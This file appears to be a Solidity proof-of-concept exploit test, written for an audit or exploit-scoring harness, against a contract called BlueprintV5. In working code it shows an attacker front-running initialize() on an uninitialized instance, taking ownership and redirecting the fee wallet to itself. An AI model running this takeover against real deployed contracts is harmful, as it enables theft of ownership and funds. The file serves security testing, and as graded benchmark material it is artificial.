// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_9009_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // 1. Harness-counted access-control bypass on a fresh uninitialized instance
        BlueprintV5 freshBypass = new BlueprintV5();
        bytes memory initData = abi.encodeCall(BlueprintV5.initialize, ());
        bool ok = _bypass("uninitializedInitialize", address(freshBypass), initData);
        assertTrue(ok, "bypass failed");
        assertTrue(freshBypass.owner() != address(0), "owner not set");
        assertTrue(freshBypass.owner() != address(this), "owner should not be deployer");
        assertEq(freshBypass.VERSION(), "5.0.0", "version not set");

        // 2. Explicit attacker takeover demonstration (same-block bundle equivalent)
        address attacker = address(0xA11CE);
        _attacker(attacker);
        BlueprintV5 fresh = new BlueprintV5();
        vm.prank(attacker);
        fresh.initialize();
        assertEq(fresh.owner(), attacker, "attacker not owner");
        assertEq(fresh.VERSION(), "5.0.0", "version not set");

        // Attacker redirects fee collection
        vm.prank(attacker);
        fresh.setFeeCollectionWalletAddress(attacker);
        assertEq(fresh.feeCollectionWalletAddress(), attacker, "fee wallet not redirected");
    }
}
